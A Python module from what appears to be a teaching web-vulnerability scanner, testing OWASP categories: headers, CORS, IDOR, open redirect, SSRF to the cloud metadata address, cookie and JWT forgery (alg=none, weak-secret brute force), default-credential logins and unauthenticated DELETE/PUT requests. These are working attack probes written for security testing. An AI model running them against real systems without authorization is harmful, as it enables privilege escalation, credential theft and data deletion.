"""
Scanner OWASP « configuration, crypto & contrôle d'accès », SANS outil externe.

Complète injection_scanner (qui couvre A05 Injection). Ici on traite le reste
du Top 10 2025, surtout les catégories qui ne se voient pas en injectant un
paramètre mais en observant le comportement du serveur :

  A01 Broken Access Control
      - IDOR : /api/users/1, /2, /3... renvoient les données d'autres comptes
      - méthodes HTTP dangereuses (PUT/DELETE acceptées sans auth)
      - zones protégées accessibles avec un cookie de rôle trafiqué
      - open redirect (?url=//evil)
      - SSRF (?url=http://127.0.0.1 / 169.254.169.254)
  A02 Security Misconfiguration
      - en-têtes de sécurité manquants, CSP, CORS permissif
      - message d'erreur verbeux (stack trace), méthode TRACE
  A04 Cryptographic Failures
      - site servi en HTTP sans redirection HTTPS / sans HSTS
  A07 Authentication Failures
      - cookies de session sans HttpOnly/Secure/SameSite
      - identifiant de session prédictible (base64 du nom d'utilisateur)
  A06 Insecure Design : logique métier côté client (prix modifiable)
  A10 Mishandling of Exceptional Conditions : 500 sur entrée inattendue

Chaque test est une méthode indépendante -> facile à se répartir à plusieurs.
"""

import base64
import re

from core.context import get_context
from core.http import HttpClient
from core.module_base import AttackModule, Severity
from core.taxonomy import vuln, info

def _is_jwt(value: str) -> bool:
    """Vrai si la valeur ressemble à un JWT (3 parties, en-tête JSON avec alg)."""
    if not isinstance(value, str) or value.count(".") != 2:
        return False
    head = value.split(".")[0]
    try:
        data = base64.urlsafe_b64decode(head + "=" * (-len(head) % 4))
        return b'"alg"' in data or b"'alg'" in data
    except Exception:
        return False


def _find_jwt(text: str) -> str:
    """Extrait le premier JWT d'un corps de réponse (JSON, HTML...)."""
    for m in re.findall(r"eyJ[\w-]+\.[\w-]+\.[\w-]*", text or ""):
        if _is_jwt(m):
            return m
    return ""


SECURITY_HEADERS = {
    "x-frame-options": ("missing_header", "Protège du clickjacking (ou via CSP frame-ancestors)."),
    "x-content-type-options": ("missing_header", "Empêche le MIME sniffing (doit valoir nosniff)."),
    "referrer-policy": ("missing_header", "Limite la fuite d'URL via le Referer."),
    "permissions-policy": ("missing_header", "Restreint les API navigateur (caméra, géoloc...)."),
}


class OwaspScanner(AttackModule):
    name = "owasp_scanner"
    description = "OWASP config/crypto/accès : en-têtes, CORS, cookies, IDOR, méthodes HTTP, open redirect, SSRF, JWT faible, logique métier"
    order = 45
    category = "Web - OWASP"

    def run(self, target, options):
        ctx = get_context(options, target)
        client = HttpClient(timeout=float(options.get("timeout", 6)))
        bases = ctx.get_web_bases(options, client)
        if not bases:
            return [info("Aucune application web à analyser")]
        findings = []
        for base in bases:
            ctx.log(f"Tests OWASP config/accès sur {base}")
            findings += self._headers_and_cookies(client, base)
            findings += self._https(client, base)
            findings += self._cors(client, base)
            findings += self._methods(client, base)
            findings += self._error_handling(client, base)
            findings += self._access_control(ctx, client, base)
            findings += self._redirect_ssrf(client, base)
            findings += self._business_logic(ctx, client, base)
            findings += self._jwt(client, base, ctx)
        return findings

    # ----------------------- A02 / A07 --------------------------------
    def _headers_and_cookies(self, client, base):
        out = []
        r = client.get(base + "/", follow_redirects=True)
        h = r.headers_dict()
        for name, (kind, why) in SECURITY_HEADERS.items():
            if name not in h:
                out.append(vuln(kind, f"En-tête de sécurité manquant : {self._canon(name)}",
                                description=why, url=base))
        if "content-security-policy" not in h:
            out.append(vuln("missing_csp", "Content-Security-Policy absente",
                            description="Sans CSP, rien ne limite les scripts chargés : défense en profondeur "
                                        "manquante contre le XSS.", url=base))
        for raw in r.header_all("set-cookie"):
            name = raw.split("=")[0].strip()
            low = raw.lower()
            flags = [f for f in ("httponly", "secure", "samesite") if f not in low]
            if flags:
                sev = Severity.MEDIUM if "httponly" in flags else Severity.LOW
                out.append(vuln("insecure_cookie", f"Cookie « {name} » sans {', '.join(flags)}",
                                description="Un cookie de session sans HttpOnly est volable par XSS ; sans Secure il "
                                            "part en clair ; sans SameSite il est exposé au CSRF.",
                                evidence=raw, url=base, severity=sev))
            # session prédictible ?
            val = raw.split("=", 1)[1].split(";")[0] if "=" in raw else ""
            if "session" in name.lower() and val:
                try:
                    decoded = base64.b64decode(val + "=" * (-len(val) % 4)).decode()
                    if decoded.isprintable() and re.fullmatch(r"[\w.@-]+", decoded):
                        out.append(vuln("predictable_session",
                                        f"Identifiant de session prédictible (« {name} »)",
                                        description="Le cookie de session est un simple encodage base64 "
                                                    f"(décodé : « {decoded} ») et non une valeur aléatoire : "
                                                    "n'importe qui peut forger la session d'un autre utilisateur.",
                                        evidence=f"{name} = {val}  ->  base64 décodé = {decoded!r}", url=base))
                except Exception:
                    pass
        return out

    def _https(self, client, base):
        if base.startswith("https"):
            r = client.get(base + "/")
            if "strict-transport-security" not in r.headers_dict():
                return [vuln("no_https", "HSTS absent sur le site HTTPS",
                             description="Sans Strict-Transport-Security, un attaquant peut forcer un retour en HTTP "
                                         "(SSL stripping).", url=base)]
            return []
        return [vuln("no_https", "Application servie en HTTP (pas de TLS)",
                     description="Tout le trafic (identifiants, cookies de session, données) circule en clair : "
                                 "interception et vol de session triviaux sur un réseau partagé (cours A04).",
                     evidence=base, url=base)]

    def _cors(self, client, base):
        r = client.get(base + "/", headers={"Origin": "https://evil.example"})
        h = r.headers_dict()
        acao = h.get("access-control-allow-origin", "")
        if acao == "https://evil.example" or acao == "*":
            creds = h.get("access-control-allow-credentials", "").lower() == "true"
            sev = Severity.HIGH if (acao != "*" and creds) else Severity.MEDIUM
            return [vuln("cors", "Politique CORS trop permissive",
                         description="Le serveur renvoie Access-Control-Allow-Origin en reflétant l'Origin de la "
                                     "requête" + (" AVEC les credentials : un site malveillant peut lire les données "
                                     "authentifiées de la victime." if creds else "."),
                         evidence=f"Origin envoyé : https://evil.example\n"
                                  f"ACAO : {acao}\nAllow-Credentials : {h.get('access-control-allow-credentials','')}",
                         url=base, severity=sev)]
        return []

    def _methods(self, client, base):
        out = []
        r = client.request("OPTIONS", base + "/")
        allow = r.header("allow", "")
        tr = client.request("TRACE", base + "/")
        if tr.status == 200 and ("TRACE" in tr.text or tr.header("content-type", "").startswith("message/http")):
            out.append(vuln("trace_enabled", "Méthode HTTP TRACE activée",
                            description="TRACE renvoie la requête reçue : exploitable en Cross-Site Tracing pour lire "
                                        "des en-têtes sensibles.", evidence=f"Allow : {allow}", url=base))
        return out

    # ----------------------- A10 --------------------------------------
    def _error_handling(self, client, base):
        out = []
        for path in ("/calc?n=0", "/product?id=", "/calc?n=abc"):
            r = client.get(base + path)
            if r.status == 500 and re.search(r"traceback|stack trace|exception|at line|\.py\"|\.java|werkzeug|debug mode", r.text, re.I):
                out.append(vuln("verbose_error", "Message d'erreur verbeux (trace d'exécution exposée)",
                                description="Une entrée inattendue provoque une erreur 500 qui renvoie la trace "
                                            "complète : versions, chemins internes, extraits de code et de requêtes "
                                            "SQL — une mine pour l'attaquant (A10 + A02).",
                                evidence=f"{path} -> {r.status}\n" + re.sub(r"<[^>]+>", "", r.text)[:500],
                                url=base + path))
                break
        return out

    # ----------------------- A01 --------------------------------------
    def _access_control(self, ctx, client, base):
        out = []
        # IDOR : objets séquentiels accessibles sans contrôle
        for tmpl in ("/api/users/{}", "/api/user/{}", "/user/{}", "/account/{}", "/invoice/{}", "/orders?id={}"):
            bodies, statuses = {}, {}
            for i in (1, 2, 3):
                r = client.get(base + tmpl.format(1000 + i if "id=" in tmpl else i))
                bodies[i], statuses[i] = r.text, r.status
            ok = [i for i in (1, 2, 3) if statuses[i] == 200 and len(bodies[i]) > 15]
            if len(ok) >= 2 and len({bodies[i] for i in ok}) >= 2 and "<html" not in bodies[ok[0]].lower()[:50]:
                out.append(vuln("idor", f"IDOR : objets accessibles par énumération ({tmpl})",
                                description="En incrémentant l'identifiant, on obtient les données d'autres "
                                            "utilisateurs sans aucun contrôle d'autorisation (A01, cours IDOR).",
                                evidence="\n".join(f"{tmpl.format(1000+i if 'id=' in tmpl else i)} -> {statuses[i]} : "
                                                   f"{bodies[i][:120]}" for i in ok),
                                url=base + tmpl.format(1)))
                if "password" in bodies[ok[0]].lower() or "email" in bodies[ok[0]].lower():
                    ctx.data["idor_endpoint"] = base + tmpl
                break
        # méthodes dangereuses sur une ressource API
        for path in (ctx.data.get("idor_endpoint", "").replace("{}", "2") or base + "/api/users/2",):
            d = client.request("DELETE", path)
            p = client.request("PUT", path, json={"role": "admin"})
            if d.status in (200, 204) or p.status in (200, 204):
                out.append(vuln("unsafe_http_method", "Méthodes HTTP de modification non protégées (PUT/DELETE)",
                                description="L'API accepte PUT/DELETE sans authentification : un attaquant peut "
                                            "modifier ou supprimer des ressources d'autres utilisateurs.",
                                evidence=f"DELETE {path} -> {d.status}\nPUT {path} -> {p.status} {p.text[:120]}",
                                url=path))
        # contrôle d'accès basé sur un cookie de rôle trafiquable
        for path in ("/admin", "/administrator", "/dashboard/admin"):
            normal = client.clone().get(base + path)
            forged = client.clone()
            forged.cookies.update({"role": "admin", "admin": "true", "is_admin": "1"})
            r = forged.get(base + path)
            if normal.status in (401, 403) and r.status == 200:
                out.append(vuln("privesc_cookie", "Élévation de privilèges via un cookie de rôle",
                                description="L'accès admin est accordé sur la foi d'un cookie (role=admin) que le "
                                            "client contrôle entièrement : il suffit de le poser pour devenir "
                                            "administrateur (A01/A08).",
                                evidence=f"Sans cookie : {path} -> {normal.status}\n"
                                         f"Avec role=admin : {path} -> {r.status}", url=base + path))
                break
        return out

    def _redirect_ssrf(self, client, base):
        out = []
        for path in ("/redirect", "/redir", "/go", "/out", "/url"):
            r = client.get(base + path, params={"url": "https://evil.example/pwn"}, follow_redirects=False)
            if r.status in (301, 302, 303, 307, 308) and "evil.example" in r.header("location", ""):
                out.append(vuln("open_redirect", f"Redirection ouverte ({path})",
                                description="Le paramètre de redirection n'est pas restreint : utilisable pour du "
                                            "phishing (URL de confiance qui renvoie vers un site malveillant).",
                                evidence=f"{path}?url=https://evil.example/pwn -> {r.status} "
                                         f"Location: {r.header('location')}", url=base + path))
                break
        for path in ("/fetch", "/proxy", "/preview", "/load"):
            r = client.get(base + path, params={"url": "http://169.254.169.254/latest/meta-data/"})
            if r.status == 200 and re.search(r"accesskey|secretaccess|metadata|ami-|instance-id|token", r.text, re.I):
                out.append(vuln("ssrf", f"Server-Side Request Forgery ({path})",
                                description="Le serveur récupère une URL fournie par l'utilisateur sans filtrage : on "
                                            "atteint des services internes (ici le point de métadonnées cloud "
                                            "169.254.169.254 qui expose des identifiants).",
                                evidence=f"{path}?url=http://169.254.169.254/... -> {r.text[:200]}", url=base + path))
                break
        return out

    # ----------------------- A06 --------------------------------------
    def _business_logic(self, ctx, client, base):
        for f in ctx.get_sitemap(base, client).forms:
            names = {i["name"].lower(): i for i in f["inputs"]}
            price = next((i for n, i in names.items() if n in ("price", "prix", "amount", "montant", "cost")), None)
            if price and f["method"] == "post" and (price["type"] == "hidden" or price["value"]):
                data = {i["name"]: i["value"] for i in f["inputs"] if i["type"] not in ("submit", "button")}
                data[price["name"]] = "0.01"
                r = client.post(f["url"], data=data)
                if r.status == 200 and "0.01" in r.text:
                    return [vuln("business_logic", "Logique métier contrôlée par le client (prix modifiable)",
                                 description="Le prix est envoyé par le formulaire dans un champ caché et accepté tel "
                                             "quel : le client peut payer le montant qu'il veut (A06 Insecure Design).",
                                 evidence=f"Champ « {price['name']} » forcé à 0.01 -> accepté :\n"
                                          f"{re.sub(r'<[^>]+>', ' ', r.text)[:200]}", url=f["url"],
                                 parameter=price["name"])]
        return []

    # ----------------------- A04 (JWT) --------------------------------
    def _harvest_jwt(self, ctx, client, base):
        """
        Récupère un JWT SANS rien coder en dur sur la cible :
          1. un cookie déjà vu qui ressemble à un JWT (eyJ...)
          2. en s'authentifiant sur des endpoints de login candidats avec les
             identifiants trouvés par la chaîne (brute_force / bypass SQL),
             complétés par quelques identifiants par défaut courants.
        """
        # 1) cookies déjà collectés
        for store in [client.cookies] + [c.get("cookies", {}) for c in ctx.credentials]:
            for v in store.values():
                if _is_jwt(v):
                    return v
        # 2) login sur endpoints candidats
        creds = [(c["username"], c["password"]) for c in ctx.credentials
                 if c.get("password") and not c["password"].startswith("(")]
        creds += [("admin", "admin"), ("guest", "guest"), ("test", "test"),
                  ("user", "user"), ("demo", "demo")]
        endpoints = ["/api/token", "/api/login", "/api/auth", "/auth/login",
                     "/login", "/oauth/token", "/api/authenticate"]
        for ep in endpoints:
            for user, pwd in creds:
                for as_json in (True, False):
                    body = {"username": user, "password": pwd}
                    r = client.post(base + ep, json=body) if as_json \
                        else client.post(base + ep, data=body)
                    if r.status == 0:
                        break           # endpoint inexistant : inutile d'insister
                    tok = _find_jwt(r.text) or next(
                        (v for v in client.cookies.values() if _is_jwt(v)), "")
                    if tok:
                        return tok
        return ""

    def _jwt(self, client, base, ctx=None):
        out = []
        tok = self._harvest_jwt(ctx, client, base) if ctx else ""
        if not tok or tok.count(".") != 2:
            return out
        h, p, s = tok.split(".")

        def dec(x):
            return base64.urlsafe_b64decode(x + "=" * (-len(x) % 4))

        def enc(b):
            return base64.urlsafe_b64encode(b).rstrip(b"=").decode()

        import json
        try:
            payload = json.loads(dec(p))
        except Exception:
            return out
        admin_eps = ["/api/admin/stats", "/api/admin", "/admin/api", "/api/admin/users"]
        def hit_admin(forged):
            """Essaie le jeton forgé sur les endpoints admin candidats."""
            for ep in admin_eps:
                r = client.get(base + ep, headers={"Authorization": "Bearer " + forged})
                if r.status == 200 and "admin only" not in r.text.lower():
                    return ep, r
            return None, None

        # 1) alg=none
        payload_admin = dict(payload, role="admin")
        none_tok = enc(json.dumps({"alg": "none", "typ": "JWT"}).encode()) + "." + enc(json.dumps(payload_admin).encode()) + "."
        ep, rn = hit_admin(none_tok)
        if ep:
            out.append(vuln("jwt_none", "JWT : algorithme « none » accepté",
                            description="Le serveur accepte un JWT dont l'en-tête indique alg=none (signature "
                                        "absente) : on forge un jeton avec role=admin et on accède aux fonctions "
                                        "d'administration (A04, CWE-347).",
                            evidence=f"Jeton forgé (alg=none, role=admin) accepté sur {ep} -> {rn.status}\n{rn.text[:160]}",
                            url=base + ep))
        # 2) secret faible (HMAC brute force)
        import hashlib, hmac
        for secret in ("secret", "password", "123456", "changeme", "jwt", "key", "admin",
                       "test", "supersecret", "secretkey", "jwtsecret", "s3cr3t", "password123"):
            sig = enc(hmac.new(secret.encode(), f"{h}.{p}".encode(), hashlib.sha256).digest())
            if hmac.compare_digest(sig, s):
                forged_payload = enc(json.dumps(dict(payload, role="admin")).encode())
                forged_sig = enc(hmac.new(secret.encode(), f"{h}.{forged_payload}".encode(), hashlib.sha256).digest())
                forged = f"{h}.{forged_payload}.{forged_sig}"
                ep2, rf = hit_admin(forged)
                out.append(vuln("jwt_weak_secret", f"JWT signé avec un secret faible (« {secret} »)",
                                description="La clé HMAC du JWT a été retrouvée par dictionnaire : on peut forger "
                                            "n'importe quel jeton, dont un jeton administrateur valide.",
                                evidence=f"Secret trouvé : « {secret} »\nJeton admin forgé -> "
                                         f"{(ep2 + ' ' + str(rf.status) + ' ' + rf.text[:120]) if ep2 else 'signature valide'}",
                                url=base))
                break
        return out

    @staticmethod
    def _canon(name):
        return "-".join(w.capitalize() for w in name.split("-"))
